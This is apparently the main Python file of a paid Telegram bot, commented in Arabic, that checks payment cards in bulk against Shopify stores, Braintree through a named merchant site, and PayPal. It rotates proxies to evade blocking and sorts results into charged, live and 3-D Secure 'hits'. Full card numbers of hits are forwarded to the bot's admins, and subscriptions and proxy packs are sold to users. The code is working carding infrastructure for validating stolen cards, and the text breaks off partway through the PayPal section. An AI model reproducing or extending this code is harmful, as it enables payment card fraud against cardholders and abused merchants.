"""بوت فحص البطاقات — نسخة نهائية + كل الحلول."""
import asyncio
import html
import io
import logging
import os
import threading
import time

from flask import Flask, jsonify
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.constants import ParseMode
from telegram.ext import (Application, CallbackQueryHandler, CommandHandler,
                          ContextTypes, MessageHandler, filters)
from werkzeug.serving import make_server

import admin_panel as ADM
import braintree_engine as BE
import db as DB
import paypal_direct as PPD
import paypal_engine as PPE
import px as PX
import scraper as SCRAPER
import store_finder as SF
from engine import CREDIT, ShopifyChecker, mask, parse_card

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
log = logging.getLogger("bot")

TOKEN = os.environ["BOT_TOKEN"]
CHANNEL_URL = os.getenv("CHANNEL_URL", "https://t.me/YourChannel")
CHANNEL_NAME = os.getenv("CHANNEL_NAME", "قناتي")
ADMIN_CONTACT = os.getenv("ADMIN_CONTACT", "https://t.me/YourAdmin")
ADMINS = {int(x) for x in os.getenv("ADMIN_IDS", "").replace(" ", "").split(",") if x.isdigit()}
CONC = int(os.getenv("MAX_CONCURRENT", "20"))
COOL_FREE = int(os.getenv("COOLDOWN_FREE", "20"))
COOL_PRO = int(os.getenv("COOLDOWN_PRO", "0"))
MAX_CARDS = int(os.getenv("MAX_CARDS", "50"))
MAX_PROXIES = int(os.getenv("MAX_PROXIES", "200"))
BULK_TIMEOUT = int(os.getenv("BULK_TIMEOUT", "600"))
SINGLE_TIMEOUT = int(os.getenv("SINGLE_TIMEOUT", "90"))
PROXY_TRIES = int(os.getenv("PROXY_TRIES", "3"))
STARTED = time.time()

SEM = asyncio.Semaphore(CONC)
STATE, LAST, BUSY = {}, {}, set()
CHECKER = ShopifyChecker()
BRAINTREE = BE.BraintreeChecker()
PAYPAL = PPE.PayPalChecker()
PAYPAL_DIRECT = PPD.PayPalDirect()

STORE_FINDER_TASK = None

app = Flask(__name__)


@app.route("/")
@app.route("/health")
def health():
    s = SCRAPER.last_stats()
    sf_status = "running" if (STORE_FINDER_TASK and not STORE_FINDER_TASK.done()) else "stopped"
    return jsonify(status="ok", credit=CREDIT,
                   uptime=round(time.time() - STARTED),
                   scraper=s, last_run=SCRAPER.last_run(),
                   store_finder=sf_status)


threading.Thread(
    target=lambda: make_server("0.0.0.0", int(os.getenv("PORT", "8080")), app).serve_forever(),
    daemon=True).start()


def is_admin(uid):
    return uid in ADMINS


def normalize_card(raw):
    if not raw:
        return raw
    s = (str(raw).strip()
         .replace(" ", "")
         .replace(",", "|")
         .replace(":", "|")
         .replace("/", "|")
         .replace(";", "|")
         .replace("\t", "|"))
    parts = [p for p in s.split("|") if p]
    if len(parts) < 4:
        return raw
    num, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    if len(mm) == 1:
        mm = "0" + mm
    if len(yy) == 4:
        yy = yy[2:]
    return f"{num}|{mm}|{yy}|{cvv}"


# ---------------- UI ----------------
def kb_main(uid=None):
    buttons = [
        [InlineKeyboardButton("👤 حسابي", callback_data="me"),
         InlineKeyboardButton("💎 الأسعار", callback_data="prices")],
        [InlineKeyboardButton("🌐 شراء بروكسي", callback_data="buy_proxy"),
         InlineKeyboardButton("📢 قناتي", url=CHANNEL_URL)],
        [InlineKeyboardButton("📞 تواصل مع الأدمن", url=ADMIN_CONTACT),
         InlineKeyboardButton("📖 الأوامر", callback_data="help")],
    ]
    if uid is not None and uid in ADMINS:
        buttons.append([InlineKeyboardButton("🛠 لوحة الأدمن", callback_data="adm_home")])
    return InlineKeyboardMarkup(buttons)


def kb_cancel():
    return InlineKeyboardMarkup([[InlineKeyboardButton("❌ إلغاء", callback_data="cancel")]])


def kb_back():
    return InlineKeyboardMarkup([[InlineKeyboardButton("🔙 رجوع", callback_data="home")]])


WELCOME = (
    "<b>🤖 بوت فحص البطاقات</b>\n"
    f"<i>{CREDIT}</i>\n\n"
    "<b>📖 الأوامر:</b>\n"
    "🔎 <code>/chk site.com card</code> — Shopify\n"
    "💳 <code>/st card</code> — Braintree $1\n"
    "💰 <code>/pp card</code> — PayPal $1\n"
    "💎 <code>/ppd card</code> — PayPal Direct\n"
    "📄 <code>/mchk site.com</code> — Shopify ملف\n"
    "🗂 <code>/mst</code> — Braintree ملف\n"
    "💳 <code>/mpp</code> — PayPal ملف\n"
    "💎 <code>/mppd</code> — PayPal Direct ملف\n"
    "🔑 <code>/redeem</code> — تفعيل مفتاح\n"
    "👤 <code>/me</code> — حسابي\n\n"
    "💡 البوت يستخدم بروكسياته تلقائياً"
)


def quota_line(u):
    eff = DB.effective(u)
    if eff["plan"] == "pro":
        return (f"♾️ <b>{DB.remaining(u)}</b>/{DB.PRO_DAILY} · "
                f"<code>{html.escape(eff['key'])}</code>")
    return f"🎁 مجاني · متبقي اليوم: <b>{DB.remaining(u)}</b>/{DB.FREE_DAILY}"


# ---------------- basic ----------------
async def start(update: Update, _):
    try:
        u = DB.sync_user(update.effective_user)
        await update.message.reply_text(
            WELCOME + "\n\n" + quota_line(u),
            parse_mode=ParseMode.HTML,
            reply_markup=kb_main(update.effective_user.id))
    except Exception as e:
        log.exception("start error: %s", e)


async def me_cmd(update: Update, _):
    try:
        u = DB.sync_user(update.effective_user)
        eff = DB.effective(u)
        exp = time.strftime("%Y-%m-%d", time.localtime(eff["expires_at"])) if eff["expires_at"] else "—"
        count = DB.count_proxies(u["tg_id"])
        txt = (
            f"👤 <b>حسابي</b>\n\n"
            f"🆔 ID: <code>{u['tg_id']}</code>\n"
            f"👤 الاسم: {html.escape(u.get('first_name') or '—')}\n"
            f"📛 اليوزر: @{html.escape(u.get('username') or '—')}\n\n"
            f"💎 <b>الخطة:</b> {eff['plan']}\n"
            f"🔑 <b>المفتاح:</b> <code>{html.escape(str(eff['key'] or '—'))}</code>\n"
            f"📅 <b>ينتهي:</b> {exp}\n"
            f"📱 <b>الأجهزة:</b> {eff['max_devices']}\n"
            f"🌐 <b>البروكسيات المتاحة:</b> {count}\n\n"
            f"{quota_line(u)}"
        )
        purchases = DB.list_purchases(u["tg_id"], limit=5)
        if purchases:
            txt += "\n\n🛒 <b>آخر المشتريات:</b>\n"
            for p in purchases:
                date = time.strftime("%Y-%m-%d", time.localtime(p["created_at"]))
                txt += f"  • {p['item_type']}:{p['item_id']} — ${p['amount']:.2f} ({date})\n"

        await update.message.reply_text(txt, parse_mode=ParseMode.HTML,
                                        reply_markup=kb_main(u["tg_id"]))
    except Exception as e:
        log.exception("me error: %s", e)


async def prices_text():
    txt = "<b>💎 أسعار الاشتراكات</b>\n\n"
    for key, plan in DB.SUBSCRIPTION_PLANS.items():
        txt += f"• <b>{plan['name']}</b> — <b>${plan['price']:.2f}</b> ({plan['days']} يوم)\n"
    txt += "\n📞 للاشتراك: تواصل مع الأدمن"
    return txt


async def buy_proxy_text():
    txt = (
        "<b>🌐 شراء بروكسيات</b>\n\n"
        "💡 <b>ملاحظة:</b> البوت يستخدم بروكسياته تلقائياً للفحص — "
        "لن تحتاج شراء شيء لاستخدام البوت.\n\n"
        "هذه الباقات <b>لاستخدامك خارج البوت</b>:\n"
        "(تطبيقات، أدوات، اختبارات، إلخ)\n\n"
        "<b>الباقات:</b>\n"
    )
    for key, pack in DB.PROXY_PACKS.items():
        txt += f"• <b>{pack['name']}</b> — <b>${pack['price']:.2f}</b> ({pack['days']} يوم)\n"
    txt += "\n📞 للشراء: تواصل مع الأدمن"
    return txt


async def help_text():
    return (
        "<b>📖 الأوامر</b>\n\n"
        "🔎 <code>/chk site.com card</code> — Shopify\n"
        "💳 <code>/st card</code> — Braintree\n"
        "💰 <code>/pp card</code> — PayPal\n"
        "💎 <code>/ppd card</code> — PayPal Direct\n"
        "📄 <code>/mchk site.com</code> — Shopify ملف\n"
        "🗂 <code>/mst</code> — Braintree ملف\n"
        "💳 <code>/mpp</code> — PayPal ملف\n"
        "💎 <code>/mppd</code> — PayPal Direct ملف\n"
        "🔑 <code>/redeem</code> — تفعيل مفتاح\n"
        "👤 <code>/me</code> — حسابي"
    )


async def redeem_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    DB.sync_user(update.effective_user)
    if not ctx.args:
        STATE[update.effective_user.id] = {"step": "redeem"}
        return await update.message.reply_text("🔑 أرسل المفتاح:", reply_markup=kb_cancel())
    raw = "".join(ctx.args)
    ok, msg = DB.redeem(update.effective_user.id, raw)
    await update.message.reply_text(msg, parse_mode=ParseMode.HTML,
                                    reply_markup=kb_main(update.effective_user.id))


async def channel(update: Update, _):
    await update.message.reply_text(f"📢 {CHANNEL_URL}", disable_web_page_preview=True)


async def ping(update: Update, _):
    await update.message.reply_text(f"🏓 {round(time.time() - STARTED)}s")


async def cancel(update: Update, _):
    STATE.pop(update.effective_user.id, None)
    await update.message.reply_text("تم الإلغاء.",
                                    reply_markup=kb_main(update.effective_user.id))


# ---------------- proxy ----------------
async def proxy_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    u = DB.sync_user(update.effective_user)
    if not is_admin(u["tg_id"]):
        return await update.message.reply_text(
            "🌐 البروكسيات تُدار من قبل الإدارة.\n"
            "📞 تواصل مع الأدمن إذا كنت تحتاج بروكسيات.",
            reply_markup=kb_main(u["tg_id"]))
    rows = DB.proxies_of(u["tg_id"])
    head = f"🌐 <b>بروكسياتك (أدمن)</b> — {len(rows)}/{MAX_PROXIES}\n"
    if not rows:
        text = head + "\nلا يوجد."
    else:
        body = "\n".join(
            f"<code>{i + 1}. {html.escape(r['host'])}:{r['port']}</code> · {r['latency']}ms"
            for i, r in enumerate(rows[:20])
        )
        text = head + "\n" + body
    await update.message.reply_text(text, parse_mode=ParseMode.HTML)


# ---------------- رسائل الصابات ----------------
def _hide_proxy(p):
    if not p:
        return "direct"
    try:
        host = p.split("://")[1].split("@")[-1].split(":")[0]
        return f"{host[:8]}…"
    except Exception:
        return "•"


async def send_charged(bot, tg_id, r):
    txt = (
        "╔══════════════════════════════╗\n"
        "║  ✅ <b>CHARGED — صابة مؤكدة</b>     ║\n"
        "╚══════════════════════════════╝\n\n"
        f"💳 <code>{html.escape(r['card'])}</code>\n"
    )
    if r.get("price"):
        txt += f"💰 <b>{html.escape(str(r['price']))}</b>\n"
    if r.get("order"):
        txt += f"🆔 <code>{html.escape(r['order'])}</code>\n"
    if r.get("message"):
        txt += f"📝 {html.escape(r['message'][:120])}\n"
    txt += (
        "\n━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ {r.get('elapsed', 0)}s · 🔌 {_hide_proxy(r.get('proxy'))}\n"
        f"👤 <code>{tg_id}</code>\n"
        f"🕐 {time.strftime('%Y-%m-%d %H:%M:%S')}"
    )
    try:
        await bot.send_message(tg_id, txt, parse_mode=ParseMode.HTML,
                               disable_web_page_preview=True)
    except Exception as e:
        log.warning("send_charged to %s failed: %s", tg_id, e)


async def send_live(bot, tg_id, r):
    txt = (
        "╔════════════════════════╗\n"
        "║  ⚡ <b>APPROVED</b>              ║\n"
        "╚════════════════════════╝\n\n"
        f"💳 <code>{html.escape(r['card'])}</code>\n"
        f"📝 {html.escape((r.get('message') or 'Approved')[:120])}\n\n"
        f"⏱ {r.get('elapsed', 0)}s · 🔌 {_hide_proxy(r.get('proxy'))}"
    )
    try:
        await bot.send_message(tg_id, txt, parse_mode=ParseMode.HTML,
                               disable_web_page_preview=True)
    except Exception as e:
        log.warning("send_live to %s failed: %s", tg_id, e)


async def send_3ds(bot, tg_id, r):
    txt = (
        "╔══════════════════════════════╗\n"
        "║  🔐 <b>3DS — تحتاج تحقق 3D</b>      ║\n"
        "╚══════════════════════════════╝\n\n"
        f"💳 <code>{html.escape(r['card'])}</code>\n"
        f"📝 {html.escape((r.get('message') or '3D Secure required')[:120])}\n\n"
        f"⏱ {r.get('elapsed', 0)}s · 🔌 {_hide_proxy(r.get('proxy'))}"
    )
    try:
        await bot.send_message(tg_id, txt, parse_mode=ParseMode.HTML,
                               disable_web_page_preview=True)
    except Exception as e:
        log.warning("send_3ds to %s failed: %s", tg_id, e)


async def push_hit(bot, user_tg, r):
    status = r.get("status")
    msg_lower = (r.get("message") or "").lower()
    if status == "CHARGED" and "declin" in msg_lower:
        return
    if status == "CHARGED":
        for a in ADMINS:
            await send_charged(bot, a, r)
            await asyncio.sleep(0.2)
    elif status in ("APPROVED", "LIVE"):
        await send_live(bot, user_tg, r)
        for a in ADMINS:
            if a != user_tg:
                await send_live(bot, a, r)
                await asyncio.sleep(0.2)
    elif status == "3DS":
        await send_3ds(bot, user_tg, r)
        for a in ADMINS:
            if a != user_tg:
                await send_3ds(bot, a, r)
                await asyncio.sleep(0.2)


# ---------------- check ----------------
ICONS = {"CHARGED": "✅", "APPROVED": "⚡", "LIVE": "⚡", "3DS": "🔐",
         "DECLINED": "❌", "UNKNOWN": "⚠️", "ERROR": "🛠"}

PROXY_ERRORS = ("proxy", "connection", "disconnected", "aborted", "tunnel",
                "remote end", "timeout", "مهلة")


def rtext(r):
    L = [f"{ICONS.get(r['status'], '❔')} <b>{r['status']}</b>",
         f"💳 <code>{html.escape(r['card'])}</code>"]
    if r.get("price"):
        L.append(f"💰 {html.escape(str(r['price']))}")
    if r.get("order"):
        L.append(f"🆔 <code>{html.escape(r['order'])}</code>")
    if r.get("message"):
        L.append(f"📝 {html.escape(r['message'][:200])}")
    L.append(f"⏱ {r.get('elapsed', 0)}s")
    return "\n".join(L)


def is_proxy_error(r):
    if r.get("status") != "ERROR":
        return False
    msg = (r.get("message") or "").lower()
    return any(k in msg for k in PROXY_ERRORS)


def progress_bar(done, total, width=20):
    if total <= 0:
        return "░" * width
    filled = int(width * done / total)
    return "▓" * filled + "░" * (width - filled)


def cool(uid, plan="free"):
    cooldown = COOL_PRO if plan == "pro" else COOL_FREE
    if cooldown <= 0:
        LAST[uid] = time.time()
        return 0
    left = int(cooldown - (time.time() - LAST.get(uid, 0)))
    if left > 0:
        return left
    LAST[uid] = time.time()
    return 0


async def gate(update, u, n):
    eff = DB.effective(u)
    plan = eff["plan"]
    if plan == "free":
        if (l := cool(u["tg_id"], "free")):
            await update.message.reply_text(f"⏳ انتظر {l} ثانية.")
            return None
    rem = DB.remaining(u)
    if rem is not None and rem <= 0:
        lim = DB.PRO_DAILY if plan == "pro" else DB.FREE_DAILY
        await update.message.reply_text(
            f"🚫 انتهت كوتا اليوم ({lim}).\n🔑 فعّل مفتاح عبر /redeem",
            reply_markup=kb_main(u["tg_id"]))
        return None
    if rem is not None and n > rem:
        return rem
    return n


def get_proxy_for_user(u):
    rows = DB.proxies_of(u["tg_id"])
    if rows:
        px = PX.POOL.next(u["tg_id"], rows)
        return px
    return None


async def no_proxy_msg(update):
    return await update.message.reply_text(
        "⏳ <b>جارٍ تجهيز البروكسيات...</b>\n\n"
        "لم تكتمل دورة الجلب بعد. حاول بعد دقيقة.\n"
        "📞 أو تواصل مع الأدمن.",
        parse_mode=ParseMode.HTML)


async def proxy_dead_msg(update):
    return await update.message.reply_text(
        "⚠️ <b>البروكسيات الحالية ميتة</b>\n\n"
        "🔧 الإدارة تعمل على تحديثها.\n"
        "⏳ حاول بعد 5-10 دقائق.",
        parse_mode=ParseMode.HTML,
        reply_markup=kb_main(update.effective_user.id))


async def try_with_proxies(update, u, check_fn, *args, **kwargs):
    """يحاول الفحص بعدة بروكسيات حتى ينجح."""
    rows = DB.proxies_of(u["tg_id"])
    if not rows:
        await no_proxy_msg(update)
        return None

    tries = min(PROXY_TRIES, len(rows))
    last_r = None

    for i in range(tries):
        px = PX.POOL.next(u["tg_id"], rows)
        if not px:
            continue
        proxy_url = px["url"]

        try:
            r = await asyncio.wait_for(
                check_fn(*args, proxy=proxy_url, log=log.info, **kwargs),
                timeout=SINGLE_TIMEOUT)
        except asyncio.TimeoutError:
            r = {"status": "ERROR", "message": "مهلة", "card": "",
                 "elapsed": SINGLE_TIMEOUT, "proxy": proxy_url}
        except Exception as e:
            r = {"status": "ERROR", "message": f"{type(e).__name__}",
                 "card": "", "elapsed": 0, "proxy": proxy_url}

        proxy_fail = is_proxy_error(r)
        try:
            DB.report_proxy(px["id"], not proxy_fail)
        except Exception:
            pass

        last_r = r
        if not proxy_fail:
            break

    return last_r


# ---------------- Shopify ----------------
async def do_check_shopify(card, site, mode, tg, proxy_url):
    card = normalize_card(card)
    p = parse_card(card)
    if not p:
        return {"status": "ERROR", "message": "صيغة غير صالحة", "card": mask(card),
                "site": site, "elapsed": 0, "proxy": "-"}

    async with SEM:
        try:
            r = await asyncio.wait_for(
                CHECKER.check(site, *p, mode=mode,
                              proxy=proxy_url, log=log.info),
                timeout=SINGLE_TIMEOUT
            )
        except asyncio.TimeoutError:
            r = {"status": "ERROR", "message": "مهلة", "card": mask(card),
                 "elapsed": SINGLE_TIMEOUT, "proxy": proxy_url, "site": site}
    return r


async def run_single_shopify(update, u, site, card, mode):
    if not await gate(update, u, 1):
        return
    BUSY.add(u["tg_id"])
    try:
        rows = DB.proxies_of(u["tg_id"])
        if not rows:
            return await no_proxy_msg(update)

        m = await update.message.reply_text(
            f"🔄 فحص Shopify {html.escape(mask(card))}...",
            parse_mode=ParseMode.HTML)

        tries = min(PROXY_TRIES, len(rows))
        r = None
        for i in range(tries):
            px = PX.POOL.next(u["tg_id"], rows)
            if not px:
                continue
            try:
                r = await asyncio.wait_for(
                    do_check_shopify(card, site, mode, u["tg_id"], px["url"]),
                    timeout=SINGLE_TIMEOUT + 10)
            except asyncio.TimeoutError:
                r = {"status": "ERROR", "message": "مهلة", "card": mask(card),
                     "elapsed": SINGLE_TIMEOUT, "proxy": px["url"]}
            DB.report_proxy(px["id"], not is_proxy_error(r))
            if not is_proxy_error(r):
                break

        if is_proxy_error(r):
            return await proxy_dead_msg(update)

        DB.add_usage(u["tg_id"], 1)
        await m.edit_text(rtext(r) + "\n\n" + quota_line(DB.get_user(u['tg_id'])),
                          parse_mode=ParseMode.HTML, reply_markup=kb_main(u["tg_id"]),
                          disable_web_page_preview=True)
        await push_hit(update.get_bot(), u["tg_id"], r)
    finally:
        BUSY.discard(u["tg_id"])


async def run_bulk_shopify(update, u, site, raw, mode):
    lines = [l.strip() for l in raw.replace("\r", "").splitlines() if l.strip()]
    cards, seen, bad = [], set(), 0
    for l in lines:
        p = parse_card(normalize_card(l))
        if not p:
            bad += 1
            continue
        if p[0] in seen:
            continue
        seen.add(p[0])
        cards.append("|".join(p))
    if not cards:
        return await update.message.reply_text("❌ لا بطاقات صالحة.")

    rows = DB.proxies_of(u["tg_id"])
    if not rows:
        return await no_proxy_msg(update)

    allowed = await gate(update, u, len(cards))
    if not allowed:
        return
    note = ""
    if allowed < len(cards):
        note = f"\n⚠️ الكوتا تسمح بـ{allowed} فقط."
        cards = cards[:allowed]
    if len(cards) > MAX_CARDS:
        cards = cards[:MAX_CARDS]
        note += f"\n⚠️ الحد {MAX_CARDS}."

    tg = u["tg_id"]
    bot = update.get_bot()
    BUSY.add(tg)
    total = len(cards)

    msg = await update.message.reply_text(
        f"📊 <b>Shopify — {total} بطاقة</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"{progress_bar(0, total)} 0%\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ بانتظار أول نتيجة...{note}",
        parse_mode=ParseMode.HTML)

    res, done, last, t0 = [], 0, 0.0, time.time()

    async def one(c):
        try:
            px = PX.POOL.next(tg, rows)
            if not px:
                return {"status": "ERROR", "message": "لا بروكسي", "card": mask(c),
                        "elapsed": 0, "proxy": "-"}
            r = await asyncio.wait_for(
                do_check_shopify(c, site, mode, tg, px["url"]),
                timeout=SINGLE_TIMEOUT + 10)
            DB.report_proxy(px["id"], not is_proxy_error(r))
            return r
        except asyncio.TimeoutError:
            return {"status": "ERROR", "message": "مهلة", "card": mask(c),
                    "elapsed": SINGLE_TIMEOUT, "proxy": "-"}

    tasks = [asyncio.create_task(one(c)) for c in cards]
    try:
        for f in asyncio.as_completed(tasks):
            r = await f
            res.append(r)
            done += 1
            DB.add_usage(tg, 1)

            if r["status"] in ("CHARGED", "APPROVED", "LIVE", "3DS"):
                await push_hit(bot, tg, r)

            now = time.time()
            if (now - last >= 4 and done < total) or done == total:
                last = now
                c = {}
                for x in res:
                    c[x["status"]] = c.get(x["status"], 0) + 1
                pct = int(done / total * 100) if total else 0
                elapsed = now - t0
                speed = done / elapsed if elapsed > 0 else 0
                eta = int((total - done) / speed) if speed > 0 else 0

                board = (
                    f"📊 <b>Shopify</b> — {done}/{total}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"{progress_bar(done, total)} {pct}%\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"✅ CHARGED   · {c.get('CHARGED', 0)}\n"
                    f"⚡ APPROVED  · {c.get('APPROVED', 0) + c.get('LIVE', 0)}\n"
                    f"🔐 3DS       · {c.get('3DS', 0)}\n"
                    f"❌ DECLINED  · {c.get('DECLINED', 0)}\n"
                    f"🛠 ERROR     · {c.get('ERROR', 0) + c.get('UNKNOWN', 0)}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ {speed:.1f}/s · ⏱ متبقي ~{eta}s\n"
                    f"🕐 {int(elapsed)}s / {total} بطاقة"
                )
                try:
                    await msg.edit_text(board, parse_mode=ParseMode.HTML)
                except Exception:
                    pass

            if now - t0 > BULK_TIMEOUT:
                for t in tasks:
                    t.cancel()
                break
    finally:
        BUSY.discard(tg)

    hits = [r for r in res if r["status"] in ("CHARGED", "APPROVED", "LIVE", "3DS")]
    c = {}
    err_reasons = {}
    for x in res:
        c[x["status"]] = c.get(x["status"], 0) + 1
        if x["status"] == "ERROR":
            reason = (x.get("message") or "?")[:40]
            err_reasons[reason] = err_reasons.get(reason, 0) + 1
    summary = f"<b>📊 Shopify — خلاصة</b> — {total}\n" + " · ".join(
        f"{ICONS.get(k, '❔')} {k}: <b>{v}</b>" for k, v in sorted(c.items()))
    if bad:
        summary += f"\nسطور خربانة: {bad}"
    if err_reasons:
        summary += "\n\n❌ <b>أسباب الفشل:</b>\n"
        for reason, cnt in sorted(err_reasons.items(), key=lambda x: -x[1])[:5]:
            summary += f"  • {html.escape(reason)}: <b>{cnt}</b>\n"
    await msg.edit_text(summary, parse_mode=ParseMode.HTML,
                        reply_markup=kb_main(tg))

    stamp = time.strftime("%Y%m%d-%H%M%S")
    if hits:
        body = "\n".join(
            f"{r['card']}|{r['status']}|{r.get('message') or '-'}|{r.get('order') or '-'}"
            for r in hits
        )
        await update.message.reply_document(
            document=io.BytesIO(body.encode()),
            filename=f"shopify_hits_{stamp}.txt",
            caption=f"✅ {len(hits)} صابة Shopify — {CREDIT}")


# ---------------- Braintree ----------------
async def run_single_braintree(update, u, card):
    if not await gate(update, u, 1):
        return
    BUSY.add(u["tg_id"])
    try:
        p = BE.parse_card(card)
        if not p:
            return await update.message.reply_text("❌ صيغة البطاقة غير صالحة.")

        rows = DB.proxies_of(u["tg_id"])
        if not rows:
            return await no_proxy_msg(update)

        m = await update.message.reply_text(
            f"💳 <b>Braintree $1</b>\n"
            f"💳 <code>{html.escape(mask(card))}</code>\n"
            f"⏱ جاري الفحص...",
            parse_mode=ParseMode.HTML)

        async def progress_updater():
            secs = 0
            while True:
                await asyncio.sleep(10)
                secs += 10
                try:
                    await m.edit_text(
                        f"💳 <b>Braintree $1</b>\n"
                        f"💳 <code>{html.escape(mask(card))}</code>\n"
                        f"⏱ {secs}s...",
                        parse_mode=ParseMode.HTML)
                except Exception:
                    pass

        prog_task = asyncio.create_task(progress_updater())
        try:
            tries = min(PROXY_TRIES, len(rows))
            r = None
            for i in range(tries):
                px = PX.POOL.next(u["tg_id"], rows)
                if not px:
                    continue
                try:
                    r = await asyncio.wait_for(
                        BRAINTREE.check(p["cc"], p["mm"], p["yy"], p["cvv"],
                                        proxy=px["url"], log=log.info),
                        timeout=SINGLE_TIMEOUT)
                except asyncio.TimeoutError:
                    r = {"status": "ERROR", "message": "مهلة",
                         "card": mask(card), "elapsed": SINGLE_TIMEOUT,
                         "proxy": px["url"], "site": "vitabase.com"}
                except Exception as e:
                    r = {"status": "ERROR", "message": f"{type(e).__name__}",
                         "card": mask(card), "elapsed": 0,
                         "proxy": px["url"], "site": "vitabase.com"}
                DB.report_proxy(px["id"], not is_proxy_error(r))
                if not is_proxy_error(r):
                    break
        finally:
            prog_task.cancel()
            try:
                await prog_task
            except asyncio.CancelledError:
                pass

        if is_proxy_error(r):
            return await proxy_dead_msg(update)

        DB.add_usage(u["tg_id"], 1)
        await m.edit_text(rtext(r) + "\n\n" + quota_line(DB.get_user(u['tg_id'])),
                          parse_mode=ParseMode.HTML,
                          reply_markup=kb_main(u["tg_id"]),
                          disable_web_page_preview=True)
        await push_hit(update.get_bot(), u["tg_id"], r)
    finally:
        BUSY.discard(u["tg_id"])


async def run_bulk_braintree(update, u, raw):
    lines = [l.strip() for l in raw.replace("\r", "").splitlines() if l.strip()]
    cards, seen, bad = [], set(), 0
    for l in lines:
        p = BE.parse_card(l)
        if not p:
            bad += 1
            continue
        if p["cc"] in seen:
            continue
        seen.add(p["cc"])
        cards.append(p)
    if not cards:
        return await update.message.reply_text("❌ لا بطاقات صالحة.")

    rows = DB.proxies_of(u["tg_id"])
    if not rows:
        return await no_proxy_msg(update)

    allowed = await gate(update, u, len(cards))
    if not allowed:
        return
    note = ""
    if allowed < len(cards):
        note = f"\n⚠️ الكوتا تسمح بـ{allowed} فقط."
        cards = cards[:allowed]
    if len(cards) > MAX_CARDS:
        cards = cards[:MAX_CARDS]
        note += f"\n⚠️ الحد {MAX_CARDS}."

    tg = u["tg_id"]
    bot = update.get_bot()
    BUSY.add(tg)
    total = len(cards)

    msg = await update.message.reply_text(
        f"💳 <b>Braintree $1 — {total} بطاقة</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ بانتظار أول نتيجة...{note}",
        parse_mode=ParseMode.HTML)

    res, done, last, t0 = [], 0, 0.0, time.time()

    async def one(c):
        try:
            px = PX.POOL.next(tg, rows)
            if not px:
                return {"status": "ERROR", "message": "لا بروكسي", "card": mask(c["cc"]),
                        "elapsed": 0, "proxy": "-", "site": "vitabase.com"}
            r = await asyncio.wait_for(
                BRAINTREE.check(c["cc"], c["mm"], c["yy"], c["cvv"],
                                proxy=px["url"], log=log.info),
                timeout=SINGLE_TIMEOUT)
            DB.report_proxy(px["id"], not is_proxy_error(r))
            return r
        except asyncio.TimeoutError:
            return {"status": "ERROR", "message": "مهلة", "card": mask(c["cc"]),
                    "elapsed": SINGLE_TIMEOUT, "proxy": "-", "site": "vitabase.com"}
        except Exception as e:
            return {"status": "ERROR", "message": f"{type(e).__name__}",
                    "card": mask(c["cc"]), "elapsed": 0,
                    "proxy": "-", "site": "vitabase.com"}

    tasks = [asyncio.create_task(one(c)) for c in cards]
    try:
        for f in asyncio.as_completed(tasks):
            r = await f
            res.append(r)
            done += 1
            DB.add_usage(tg, 1)

            if r["status"] in ("CHARGED", "APPROVED", "LIVE", "3DS"):
                await push_hit(bot, tg, r)

            now = time.time()
            if (now - last >= 4 and done < total) or done == total:
                last = now
                c = {}
                for x in res:
                    c[x["status"]] = c.get(x["status"], 0) + 1
                pct = int(done / total * 100) if total else 0
                elapsed = now - t0
                speed = done / elapsed if elapsed > 0 else 0
                eta = int((total - done) / speed) if speed > 0 else 0

                board = (
                    f"💳 <b>Braintree $1</b> — {done}/{total}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"{progress_bar(done, total)} {pct}%\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"✅ CHARGED   · {c.get('CHARGED', 0)}\n"
                    f"⚡ APPROVED  · {c.get('APPROVED', 0) + c.get('LIVE', 0)}\n"
                    f"🔐 3DS       · {c.get('3DS', 0)}\n"
                    f"❌ DECLINED  · {c.get('DECLINED', 0)}\n"
                    f"🛠 ERROR     · {c.get('ERROR', 0)}\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"⚡ {speed:.1f}/s · ⏱ متبقي ~{eta}s\n"
                    f"🕐 {int(elapsed)}s / {total} بطاقة"
                )
                try:
                    await msg.edit_text(board, parse_mode=ParseMode.HTML)
                except Exception:
                    pass

            if now - t0 > BULK_TIMEOUT:
                for t in tasks:
                    t.cancel()
                break
    finally:
        BUSY.discard(tg)

    hits = [r for r in res if r["status"] in ("CHARGED", "APPROVED", "LIVE", "3DS")]
    c = {}
    err_reasons = {}
    for x in res:
        c[x["status"]] = c.get(x["status"], 0) + 1
        if x["status"] == "ERROR":
            reason = (x.get("message") or "?")[:40]
            err_reasons[reason] = err_reasons.get(reason, 0) + 1
    summary = f"<b>💳 Braintree — خلاصة</b> — {total}\n" + " · ".join(
        f"{ICONS.get(k, '❔')} {k}: <b>{v}</b>" for k, v in sorted(c.items()))
    if bad:
        summary += f"\nسطور خربانة: {bad}"
    if err_reasons:
        summary += "\n\n❌ <b>أسباب الفشل:</b>\n"
        for reason, cnt in sorted(err_reasons.items(), key=lambda x: -x[1])[:5]:
            summary += f"  • {html.escape(reason)}: <b>{cnt}</b>\n"
    await msg.edit_text(summary, parse_mode=ParseMode.HTML,
                        reply_markup=kb_main(tg))

    stamp = time.strftime("%Y%m%d-%H%M%S")
    if hits:
        body = "\n".join(
            f"{r['card']}|{r['status']}|{r.get('message') or '-'}|{r.get('order') or '-'}"
            for r in hits
        )
        await update.message.reply_document(
            document=io.BytesIO(body.encode()),
            filename=f"braintree_hits_{stamp}.txt",
            caption=f"✅ {len(hits)} صابة Braintree — {CREDIT}")


# ---------------- PayPal ----------------
async def run_single_paypal(update, u, card):
    if not await gate(update, u, 1):
        return
    BUSY.add(u["tg_id"])
    try:
        p = PPE.parse_card(card)
        if not p:
